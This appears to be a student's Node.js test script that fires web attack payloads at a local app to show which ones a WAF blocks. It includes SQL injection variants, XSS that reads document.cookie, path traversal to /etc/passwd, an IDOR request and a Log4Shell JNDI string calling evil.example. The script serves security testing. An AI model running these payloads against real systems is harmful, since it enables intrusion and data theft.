// Assignment 2, step 5: show an attack the WAF stops, then try the same idea in another form.
// Run: node tests/waf-demo.mjs   (prints a table; used as evidence in the report)
import { request } from './lib.mjs';

const attempts = [
  ['SQLi, classic',               '/api/messages/search?from=' + encodeURIComponent("alice' OR '1'='1' --")],
  ['SQLi, UNION',                 '/api/messages/search?from=' + encodeURIComponent("x' UNION SELECT username,sub FROM users--")],
  ['XSS, script tag',             '/?q=' + encodeURIComponent('<script>alert(document.cookie)</script>')],
  ['XSS, event handler',          '/?q=' + encodeURIComponent('<img src=x onerror=alert(1)>')],
  ['Path traversal',              '/js/..%2f..%2f..%2fetc%2fpasswd'],
  ['Log4Shell-style',             '/?x=' + encodeURIComponent('${jndi:ldap://evil.example/a}')],
  // Other forms of the same idea:
  ['SQLi, case/comment obfuscated', '/api/messages/search?from=' + encodeURIComponent("alice'/**/oR/**/'a'='a")],
  ['SQLi, in JSON body (POST)',   null],
  ['Business-logic: other user id', '/api/messages/00000000-0000-0000-0000-000000000001'],
  ['Huge line number (valid syntax)', null],
];

const rows = [];
for (const [name, path] of attempts) {
  let r;
  if (name.startsWith('SQLi, in JSON')) {
    r = await request('https://app.localhost/api/messages', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ recipient: "bob'||(SELECT 1)||'", lineNumber: 1, ciphertext: 'A', mac: '0'.repeat(64) }),
    });
  } else if (name.startsWith('Huge')) {
    r = await request('https://app.localhost/api/messages', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ recipient: 'bob', lineNumber: 99999, ciphertext: 'A', mac: '0'.repeat(64) }),
    });
  } else {
    r = await request(`https://app.localhost${path}`);
  }
  const by = r.status === 403 ? 'WAF (403)' : r.status === 401 ? 'API: no token (401)' : `app (${r.status})`;
  rows.push({ attack: name, status: r.status, stoppedBy: by });
}
console.table(rows);
